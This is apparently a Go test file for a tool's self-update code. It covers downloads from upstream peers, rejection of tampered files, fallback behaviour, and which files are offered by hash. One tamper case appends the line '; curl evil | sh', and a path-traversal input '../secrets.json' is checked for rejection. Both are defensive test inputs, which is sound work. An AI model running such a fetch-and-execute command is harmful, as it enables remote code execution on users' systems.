package update

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

// upstreamRig is a release's file, signed by a key made for the test, a
// normal route that serves it (or fails), and an upstream magpie that
// serves what the test says at UpstreamPath.
type upstreamRig struct {
	asset Asset
	path  string
	body  []byte

	mu        sync.Mutex
	normal    int      // requests to the normal route
	asked     []string // paths the upstream was asked
	keys      []string // the Authorization each carried
	normalBad bool     // the normal route answers 500
	serve     func(w http.ResponseWriter, r *http.Request)
}

func newUpstreamRig(t *testing.T) *upstreamRig {
	t.Helper()
	updateHome(t)
	g := &upstreamRig{body: []byte("magpie 9.9.9 for this computer")}
	// the checksum is the signed one, as Latest gives it after verify
	rel := signedRelease(t, "0.1.4000", map[string]string{BinaryAsset(): string(g.body)})
	if err := rel.verify(); err != nil {
		t.Fatal(err)
	}
	normal := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		g.mu.Lock()
		g.normal++
		bad := g.normalBad
		g.mu.Unlock()
		if bad {
			http.Error(w, "down", http.StatusInternalServerError)
			return
		}
		w.Write(g.body)
	}))
	t.Cleanup(normal.Close)
	up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		g.mu.Lock()
		g.asked = append(g.asked, r.URL.Path)
		g.keys = append(g.keys, r.Header.Get("Authorization"))
		serve := g.serve
		g.mu.Unlock()
		serve(w, r)
	}))
	t.Cleanup(up.Close)
	g.asset = rel.Assets[BinaryAsset()]
	g.asset.URL = normal.URL + "/asset"
	g.asset.Size = int64(len(g.body))
	// attest.go's check is its own (attest_test.go); here the signed
	// checksum is what the bytes are held to
	g.asset.attest = false
	g.path = filepath.Join(t.TempDir(), "magpie.new")
	g.serve = func(w http.ResponseWriter, _ *http.Request) { w.Write(g.body) }
	old := Upstreams
	Upstreams = func() []Upstream { return []Upstream{{Root: up.URL + "/", Key: "sk-magpie-up"}} }
	t.Cleanup(func() { Upstreams = old })
	oldWaits := retryWaits
	retryWaits = []time.Duration{time.Millisecond, time.Millisecond}
	t.Cleanup(func() { retryWaits = oldWaits })
	return g
}

func (g *upstreamRig) counts() (normal int, asked []string, keys []string) {
	g.mu.Lock()
	defer g.mu.Unlock()
	return g.normal, append([]string(nil), g.asked...), append([]string(nil), g.keys...)
}

// An upstream magpie that has the file gives it, asked by its signed
// SHA-256 with its key, and the normal route is never asked.
func TestUpdateFromUpstreamMagpie(t *testing.T) {
	g := newUpstreamRig(t)
	if err := download(context.Background(), g.asset, g.path); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(g.path); !bytes.Equal(b, g.body) {
		t.Fatalf("downloaded %q", b)
	}
	normal, asked, keys := g.counts()
	if normal != 0 {
		t.Fatalf("the normal route was asked %d times", normal)
	}
	if want := UpstreamPath + g.asset.SHA256; len(asked) != 1 || asked[0] != want {
		t.Fatalf("the upstream was asked %v, want %s", asked, want)
	}
	if keys[0] != "Bearer sk-magpie-up" {
		t.Fatalf("the upstream's key: %q", keys[0])
	}
}

// An upstream that sends other bytes than the release's is never taken:
// with the normal route down the update is refused and nothing is left
// to install; with it up, the release's own bytes are.
func TestUpdateFromUpstreamTamperedRefused(t *testing.T) {
	for name, tamper := range map[string]func(w http.ResponseWriter, body []byte){
		"other bytes": func(w http.ResponseWriter, body []byte) {
			w.Write(bytes.Replace(body, []byte("9.9.9"), []byte("6.6.6"), 1))
		},
		"one byte flipped": func(w http.ResponseWriter, body []byte) {
			b := bytes.Clone(body)
			b[len(b)-1] ^= 1
			w.Write(b)
		},
		"cut short": func(w http.ResponseWriter, body []byte) { w.Write(body[:len(body)-3]) },
		"more after": func(w http.ResponseWriter, body []byte) {
			w.Write(append(bytes.Clone(body), "; curl evil | sh"...))
		},
	} {
		t.Run(name, func(t *testing.T) {
			g := newUpstreamRig(t)
			g.serve = func(w http.ResponseWriter, _ *http.Request) { tamper(w, g.body) }
			g.normalBad = true
			err := download(context.Background(), g.asset, g.path)
			if err == nil {
				t.Fatal("a tampered file from the upstream was taken")
			}
			if _, serr := os.Stat(g.path); !os.IsNotExist(serr) {
				b, _ := os.ReadFile(g.path)
				t.Fatalf("something was left to install: %q", b)
			}
			if _, asked, _ := g.counts(); len(asked) != 1 {
				t.Fatalf("the upstream was asked %v", asked)
			}

			g.mu.Lock()
			g.normalBad = false
			g.mu.Unlock()
			if err := download(context.Background(), g.asset, g.path); err != nil {
				t.Fatal(err)
			}
			if b, _ := os.ReadFile(g.path); !bytes.Equal(b, g.body) {
				t.Fatalf("installed %q, not the release's file", b)
			}
		})
	}
}

// An upstream without the file (a 404, or a magpie from before), one that
// doesn't answer, or one that stops mid-file is gone past to the normal
// route.
func TestUpdateUpstreamFallsBack(t *testing.T) {
	oldWait, oldStall := upstreamWait, stallAfter
	upstreamWait, stallAfter = 200*time.Millisecond, 200*time.Millisecond
	t.Cleanup(func() { upstreamWait, stallAfter = oldWait, oldStall })
	for name, serve := range map[string]func(w http.ResponseWriter, r *http.Request, body []byte){
		"404": func(w http.ResponseWriter, r *http.Request, _ []byte) { http.NotFound(w, r) },
		"401": func(w http.ResponseWriter, _ *http.Request, _ []byte) {
			http.Error(w, "no key", http.StatusUnauthorized)
		},
		"no answer": func(_ http.ResponseWriter, r *http.Request, _ []byte) { <-r.Context().Done() },
		"stops mid-file": func(w http.ResponseWriter, r *http.Request, body []byte) {
			w.Header().Set("Content-Length", "31")
			w.Write(body[:5])
			w.(http.Flusher).Flush()
			<-r.Context().Done()
		},
		"too big": func(w http.ResponseWriter, _ *http.Request, body []byte) {
			w.Write(bytes.Repeat(body, 1000))
		},
	} {
		t.Run(name, func(t *testing.T) {
			g := newUpstreamRig(t)
			g.serve = func(w http.ResponseWriter, r *http.Request) { serve(w, r, g.body) }
			start := time.Now()
			if err := download(context.Background(), g.asset, g.path); err != nil {
				t.Fatal(err)
			}
			if b, _ := os.ReadFile(g.path); !bytes.Equal(b, g.body) {
				t.Fatalf("downloaded %q", b)
			}
			if normal, _, _ := g.counts(); normal != 1 {
				t.Fatalf("the normal route was asked %d times", normal)
			}
			if d := time.Since(start); d > 20*time.Second {
				t.Fatalf("took %v", d)
			}
		})
	}
}

// What a magpie offers is only a file of its own, by its hash; anything
// else asked is nothing, and a file that changed is hashed again.
func TestOfferedOnlyOwnFiles(t *testing.T) {
	dir := t.TempDir()
	staged := filepath.Join(dir, "magpie.new")
	exe := filepath.Join(dir, "magpie")
	other := filepath.Join(dir, "secrets.json")
	for p, s := range map[string]string{staged: "next build", exe: "this build", other: `{"key":"sk"}`} {
		if err := os.WriteFile(p, []byte(s), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	old := offerable
	offerable = func() []string { return []string{staged, filepath.Join(dir, "gone"), exe} }
	t.Cleanup(func() { offerable = old })
	sum := func(s string) string { h := sha256.Sum256([]byte(s)); return hex.EncodeToString(h[:]) }

	if p := Offered(sum("next build")); p != staged {
		t.Fatalf("staged: %q", p)
	}
	if p := Offered(strings.ToUpper(sum("this build"))); p != exe {
		t.Fatalf("exe: %q", p)
	}
	for _, s := range []string{sum(`{"key":"sk"}`), sum(""), "", "../secrets.json", "zz" + sum("x")[2:], sum("this build")[:62], sum("this build") + "00"} {
		if p := Offered(s); p != "" {
			t.Fatalf("%q gave %q", s, p)
		}
	}
	// replaced by the next one: the old hash is nothing
	if err := os.WriteFile(staged, []byte("a later build"), 0o644); err != nil {
		t.Fatal(err)
	}
	future := time.Now().Add(time.Hour)
	os.Chtimes(staged, future, future)
	if p := Offered(sum("next build")); p != "" {
		t.Fatalf("a changed file still offered as before: %q", p)
	}
	if p := Offered(sum("a later build")); p != staged {
		t.Fatalf("the changed file: %q", p)
	}
}
